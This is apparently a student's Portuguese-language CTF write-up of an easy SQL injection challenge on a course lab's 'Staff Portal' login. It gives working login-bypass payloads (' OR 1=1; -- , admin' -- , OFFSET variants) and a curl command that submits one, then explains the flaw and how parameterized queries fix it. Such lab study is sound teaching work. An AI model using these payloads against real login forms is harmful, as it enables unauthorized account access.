# sqli1 — Staff Portal: login bypass com `' OR 1=1; --`

| | |
|---|---|
| Tipo | sqli |
| Alvo | `http://sqli1.chal.deti:8030` |
| CWEs dados | CWE-89 (SQL Injection) |
| Dicas dadas | "A little door for the IT crew. One wrong line and it swings wide. Who's on shift today?" (dificuldade: easy) |
| Flag | submetida na plataforma |

## TL;DR (para o exame)

Login da "Staff Portal" vulnerável a SQLi (SQLite). No campo username: `' OR 1=1; -- `
(qualquer password) → a condição fica sempre verdadeira, entra-se como o primeiro utilizador
(o admin) e a flag aparece na página depois do login.

## Como reconhecer

- CWE-89 = SQL injection; numa app que é só um formulário de login → login bypass.
- "A little door for the IT crew" = portal de login dos funcionários.
- "One wrong line and it swings wide" = uma linha/aspa a mais e a porta (o login) abre-se.
- "Who's on shift today?" = a flag está na informação do utilizador com que se entra.

## Passo a passo

1. `/` → formulário de login (username + password).
2. Testar uma aspa `'` no username → erro ou comportamento diferente = input entra na query.
3. Username `' OR 1=1; -- ` e password qualquer → login aceite.
4. A página do utilizador logado mostra a flag.

## Payload / exploit final

```
username: ' OR 1=1; -- 
password: x
```
```bash
export T=http://sqli1.chal.deti:8030
curl -s -c j -L -d "username=' OR 1=1; -- &password=x" $T/login | grep -o 'flag{[^}]*}'
```
(confirmar a rota e os nomes dos campos no F12 → Network; o `--` precisa de um espaço depois
em MySQL, em SQLite não, mas não faz mal pôr)

Alternativa com o nome do utilizador: `admin' -- ` (entra direto como admin).

## Porque funciona

O servidor monta a query juntando o texto do utilizador:
```sql
SELECT * FROM users WHERE username='<u>' AND password='<p>'
```
Com o payload fica:
```sql
SELECT * FROM users WHERE username='' OR 1=1; -- ' AND password='x'
```
A `'` fecha a string, `OR 1=1` torna o `WHERE` verdadeiro para todas as linhas e o `--` comenta
o resto (a verificação da password). A query devolve todos os utilizadores e a app aceita a
primeira linha, que normalmente é o admin.

## Correção

Queries parametrizadas (prepared statements): `cursor.execute("... WHERE username=? AND
password=?", (u, p))`. Assim o input é sempre tratado como dado, nunca como SQL. Além disso:
guardar passwords com hash lento (bcrypt/Argon2) e comparar no código, mensagens de erro
genéricas e limite de tentativas.

## Becos sem saída / notas

- Se `' OR 1=1` entrar com o utilizador errado (a flag é de outro), escolher o utilizador:
  `admin' -- ` ou `' OR 1=1 LIMIT 1 OFFSET 1 -- ` (2.º, 3.º, ...).
- Comentários por DBMS: `-- ` (todos), `#` (MySQL), `/*` (vários).
- Se a password for comparada com hash na query (`password=MD5('<p>')`), injetar só no username.

## Notas relacionadas

- [auth-bypass](../../../../06-sqli/auth-bypass.md)
- [detection](../../../../06-sqli/detection.md)
- [dbms-cheatsheet](../../../../06-sqli/dbms-cheatsheet.md)
